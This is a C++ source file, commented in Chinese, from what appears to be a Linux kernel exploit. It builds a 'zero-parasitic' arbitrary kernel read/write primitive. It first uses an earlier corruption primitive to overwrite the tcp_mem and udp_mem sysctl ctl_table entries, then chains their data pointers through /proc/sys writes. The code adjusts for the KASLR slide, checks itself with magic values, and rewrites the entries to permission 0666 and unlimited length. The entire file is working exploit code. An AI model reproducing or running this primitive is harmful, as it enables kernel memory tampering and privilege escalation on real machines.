#include "prim2.h"
#include <cstring>
#include "../tools.h"
#include "fcntl.h"
#include "../const.h"
#include <fstream>
#include <unistd.h>
#include <asm-generic/unistd.h>
using std::cout, std::hex, std::dec, std::string, std::ifstream;
void Prim2::read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, bool quiet) {
    Print print("零寄生读");
    std::lock_guard lg(rw_mtx);
    //相比Prim类，此原语不耗槽、无寄生写，所以无需保存上次读的地址节约槽（反而增加代码复杂度）
    write_rt_nolock(LINK_TCPMEM_DATA+kaslr_slide, addr, print, quiet);
    data = get_api(n);
    {
        auto s = ultohex(LINK_UDPMEM_DATA + kaslr_slide, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_udpmem_data, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使tcpmem.data = &udpmem.data失败：",strerror(errno));
            exit(1);
        }
    }
    {
        //自检：恢复后 tcp 文件打印的是 *(tcpmem.data) = *(udp.data)，此刻 udp.data = &tcpmem.data
        //所以必须读回 LINK_TCPMEM_DATA；一旦不是就立刻停手，别把坏指针带进下一次写原语
        std::ifstream ifs(PATH_TCP);
        std::string buf;
        ifs >> buf;
        unsigned long got = buf.empty() ? 0 : stoul(buf);
        if (buf.empty() || got != LINK_TCPMEM_DATA + kaslr_slide) {
            print("恢复tcpmem.data失败，读回 = ", buf.empty() ? std::string("<空>") : ultohex(got, true));
            print("继续跑会在 *(tcpmem.data) 上乱写，先退出");
            exit(1);
        }
    }
}

void Prim2::write_rt(unsigned long addr, unsigned long val, bool quiet) {
    Print print("零寄生写");
    std::lock_guard lg(rw_mtx);
    write_rt_nolock(addr, val, print, quiet);
}

Prim2::Prim2() {
    Print print("Prim2构造");
    std::vector<unsigned long> data;

    //检查Prim是否失效。注意：Prim::read_link 会把 tcpmem.data 留在 LINK_LOCK_START（且不恢复），
    //必须放在"tcpmem.data = &udpmem.data"建立之前，否则上面那个不变量当场被破坏
    Prim::getInstance().write_link(LINK_LOCK_START, LINK_LOCK_START, 1);
    Prim::getInstance().read_link(LINK_LOCK_START, data, 1, 1);//确保Prim写进去了
    if (data[0] != LINK_LOCK_START + kaslr_slide) {
        print("Prim已经失效，LOCK_START = ", ultohex(data[0], true));
        exit(1);
    }

    print("自指tcpmem.data");
    //踩maxlen和mode，实测构造时无影响，构造完成后修复
    // struct ctl_table {
    //     const char  *              procname;             /*     0     8 */
    //     void *                     data;                 /*     8     8 */
    //     int                        maxlen;               /*    16     4 */
    //     umode_t                    mode;                 /*    20     2 */
    //     /* XXX 2 bytes hole, try to pack */
    //     struct ctl_table *         child;                /*    24     8 */
    //     proc_handler *             proc_handler;         /*    32     8 */
    //     ···
    // };
    // 大小：64
    Prim::getInstance().write_link(LINK_TCPMEM_DATA, LINK_TCPMEM_DATA, 1);
    {
        //回读
        ifstream ifs(PATH_TCP);
        string buf;
        ifs >> buf;
        if (buf != std::to_string(LINK_TCPMEM_DATA + kaslr_slide)) {
            print("用户态接口读出来不对。可能写错了位置");
            print("读取结果 = ", ultohex(stoul(buf), true));
            exit(1);
        }
    }

    print("让tcpmem.data指到udpmem.data");
    fd_tcpmem_data = open(PATH_TCP, O_WRONLY);
    if (fd_tcpmem_data < 0) {
        print("打开",PATH_TCP,"失败：",strerror(errno));
        exit(1);
    }
    fd_udpmem_data = open(PATH_UDP, O_WRONLY);
    if (fd_udpmem_data < 0) {
        print("打开",PATH_UDP,"失败：",strerror(errno));
        exit(1);
    }
    {
        auto s = ultohex(LINK_UDPMEM_DATA + kaslr_slide, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_tcpmem_data, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使tcpmem.data = &udpmem.data失败：",strerror(errno));
            exit(1);
        }
    }
    {
        //回读。此刻 tcpmem.data 已指向 udp 表项的 .data 字段，
        //文件打印的是该字段里存的内容（&sysctl_udp_mem），不是字段地址
        ifstream ifs(PATH_TCP);
        string buf;
        ifs >> buf;
        if (stoul(buf) != LINK_UDPMEM_VAR + kaslr_slide) {
            print("用户态接口读出来不对");
            print("读取结果 = ", ultohex(stoul(buf), true), " 期望 = ", ultohex(LINK_UDPMEM_VAR + kaslr_slide, true));
            exit(1);
        }
    }
    //此时已构造完成，可调用成员函数

    print("Prim2自校验...");
    //把第一个槽前8字节写成魔数
    write_rt(LINK_LOCK_START+kaslr_slide, 0xBAB1D011);
    read_rt(LINK_LOCK_START+kaslr_slide, data, 1);
    if (data[0] != 0xBAB1D011) {
        print("Prim2未构造成功：LOCK_START读取结果 = ", ultohex(data[0], true));
        exit(1);
    }

    print("修复tcpmem.data自指和Prim构造函数寄生写，顺便改权限为0666");
    //顺便设权为0666，注意内核帮我们转成小端
    write_rt(LINK_TCPMEM_DATA+8+kaslr_slide, 0x000001b6'0FFFFFFF);//无限长读原语
    write_rt(LINK_UDPMEM_DATA+8+kaslr_slide, 0x000001b6'00000018);

    print("零寄生写原语构建完成");
}

Prim2::~Prim2() {
    close(fd_tcpmem_data);
    close(fd_udpmem_data);
}

void Prim2::check_addr(unsigned long addr) {
    if (getenv("SKIP_ADDR_GUARD")) return;
    Print print("check_addr");
    if (addr % 8 != 0) {
        print("addr不是8字节对齐");
        exit(1);
    }
    //Prim::check_addr()同款约束
    cout << hex;
    const unsigned long data_start = LINK_DATA_START + kaslr_slide, data_end = LINK_DATA_STOP + kaslr_slide;
    auto in = [](unsigned long a, unsigned long n, unsigned long lo, unsigned long hi) {
        return a >= lo && a + n <= hi;
    };
    auto writable = [&](unsigned long a, unsigned long n) {
        return in(a, n, data_start, data_end); //没放行直接映射区，嫌麻烦我懒得补
    };
    if (!writable(addr, 8)) {
        print("addr=",addr," 不在可写的内核数据段/线性映射内");
        print("data_start = ", data_start," data_end = ", data_end);
        exit(1);
    }
    cout << dec;
}

void Prim2::write_rt_nolock(unsigned long addr, unsigned long val, Print &print, bool quiet) {
    if (!quiet) print("===== addr = ",ultohex(addr, true)," val = ",ultohex(val, true));
    check_addr(addr);
    {
        auto s = ultohex(addr, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_tcpmem_data, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使*udp_mem.data = addr失败：",strerror(errno));
            exit(1);
        }
    }
    {
        auto s = ultohex(val, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_udpmem_data, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使*addr = val失败：",strerror(errno));
            exit(1);
        }
    }
    if (!quiet) print("##### 结束");
}